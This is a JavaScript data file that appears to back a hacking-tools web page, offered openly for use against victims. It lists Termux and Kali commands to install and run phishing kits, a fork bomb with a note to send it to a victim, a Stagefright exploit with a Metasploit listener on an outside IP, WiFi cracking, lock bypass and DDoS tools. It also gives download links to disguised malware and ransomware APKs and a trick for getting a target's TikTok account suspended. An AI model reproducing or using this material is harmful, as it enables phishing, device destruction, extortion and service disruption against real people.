const C8_TOOLS_CATEGORIES = [
  {
    id: "termux-cmd",
    title: "TERMUX CMD",
    items: [
      {
        title: "CREATING FAKE PAGES",
        fullWidth: true,
        note: "Demon script setup and launch commands.",
        code: `apt update
apt upgrade
apt install python2
apt install git
apt install php
git clone https://github.com/noob-hackers/demon
ls
cd demon
bash demon.sh`
      },
      {
        title: "PUBG HACK",
        fullWidth: false,
        note: "PUBG-BGMI_Phishing clone and setup commands.",
        code: `pkg update -y && pkg upgrade -y
pkg install git wget
git clone https://github.com/OnlineHacKing/PUBG-BGMI_Phishing.git
cd PUBG-BGMI_Phishing
chmod +x *
bash Android-Setup
PUBG-BGMI_Phishing`
      },
      {
        title: "PHONE FREEZE",
        fullWidth: false,
        note: "Send to victim to run in Termux; freezes and overheats the device.",
        code: `:(){ :|:& };:`
      },
      {
        title: "PHONE HACK VIA TERMUX",
        fullWidth: true,
        note: "Stagefright MP4 embed and Metasploit listener commands.",
        code: `git clone https://github.com/fireworm0/Exploit-Android-Stagefright
cd Exploit-Android-Stagefright
python2 mp4.py -c 127.0.0.1 -p 4444

# Metasploit commands:
msfconsole
set payload android/browser/stagefright_mp4_tx3g_64b
set lhost 45.82.72.101
set lport 8080
exploit`
      },
      {
        title: "VIRUS BOMB PHONE",
        fullWidth: true,
        note: "AhmiiVirus-alsharabi setup commands. Run option 1, enter a command, press Enter twice, then copy the generated link.",
        code: `pkg update -y
pkg upgrade -y
pkg install git -y
pkg install python -y
pkg install python2 -y
pkg install bash -y
git clone https://github.com/sadamshr3be/AhmiiVirus-alsharabi
cd AhmiiVirus-alsharabi
chmod +x *
bash AhmiiVirus.sh`
      },
      {
        title: "TIKTOK SUSPENSION",
        fullWidth: false,
        note: "Convince target to place this exact text in their bio.",
        code: `l m 5`
      }
    ]
  },
  {
    id: "kali",
    title: "KALI",
    items: [
      {
        title: "WIFI HACK",
        fullWidth: true,
        note: "WIFI-HACKING tool (Monitor/Scan/Handshake/WPS/Crack) for Kali Linux and Termux.",
        code: `# Kali Linux:
sudo apt-get update && apt-get install git
git clone https://github.com/U7P4L-IN/WIFI-HACKING.git
ls
cd WIFI-HACKING
ls
sudo python3 WIFI.py

# Termux:
apt update
apt install git
apt install python
apt install python3
apt install cmatrix
rm -rf WIFI-HACKING
git clone --depth=1 https://github.com/U7P4L-IN/WIFI-HACKING.git
cd WIFI-HACKING
ls
python WIFI.py`
      },
      {
        title: "PH SECURITY BREAK",
        fullWidth: true,
        note: "CiLocks Linux installation commands. Tutorial: https://t.me/A_LTB/2299",
        code: `git clone https://github.com/tegal1337/CiLocks
cd CiLocks
chmod +x cilocks
sudo bash cilocks`
      },
      {
        title: "DDOS ATTACK ON WEB",
        fullWidth: true,
        note: "DDoS-Ripper setup and launch commands across Termux, Kali Linux, and Windows.",
        code: `# Termux:
pkg install git -y
pkg install python -y
pkg install python3 -y
git clone https://github.com/palahsu/DDoS-Ripper.git
cd DDoS-Ripper
ls
python3 DRipper.py

# Activate:
python3 DRipper.py -s ip Address -t 135

# Kali Linux:
sudo apt install git
git clone https://github.com/palahsu/DDoS-Ripper.git
cd DDoS-Ripper
ls
python3 DRipper.py

# Windows:
git clone https://github.com/palahsu/DDoS-Ripper
cd DDoS-Ripper
ls
python3 DRipper.py`
      }
    ]
  },
  {
    id: "virus",
    title: "VIRUS",
    items: [
      {
        title: "VIRUS 1",
        fullWidth: false,
        note: "ZIP archive nicknamed 'the bomb'; infects device upon extraction.",
        code: `https://www.mediafire.com/file/jcnpu4v2iwnyfk8/bom-zip.zip/file`
      },
      {
        title: "VIRUS 2",
        fullWidth: true,
        note: "Disguised APK payload aimed at formatting/deleting device data.",
        code: `https://up.top4top.net/downloadf-994hqqr30-apk.html`
      },
      {
        title: "VIRUS 3",
        fullWidth: true,
        note: "RANSOMWARE APK — Password: 012053",
        code: `https://www.mediafire.com/file/97dnolxd96i6g0n/%25D9%2588%25D8%25A7%25D8%25AA%25D8%25B3%25D8%25A7%25D8%25A8.apk/file

RANSOMWARE
PASSWORD: 012053`
      },
      {
        title: "VIRUS 4",
        fullWidth: true,
        note: "Disguised as a Facebook app; causes system damage.",
        code: `https://www.file-up.org/j89q6qn20465`
      }
    ]
  },
  {
    id: "tools",
    title: "TOOLS",
    items: [
      {
        title: "IP GRAB",
        fullWidth: true,
        note: "IP-info tool for gathering IP details and target location.",
        code: `apt update
pkg install git
git clone https://github.com/IVAN-DARK/IP-info
cd IP-info
bash install.sh`
      },
      {
        title: "DATA COLLECTION",
        fullWidth: true,
        note: "PhoneInfoga OSINT phone number analysis tool (publicly available data only).",
        code: `git clone https://github.com/sundowndev/PhoneInfoga
cd PhoneInfoga
python3 phoneinfoga.py -n "+201234567890"`
      }
    ]
  }
];
        
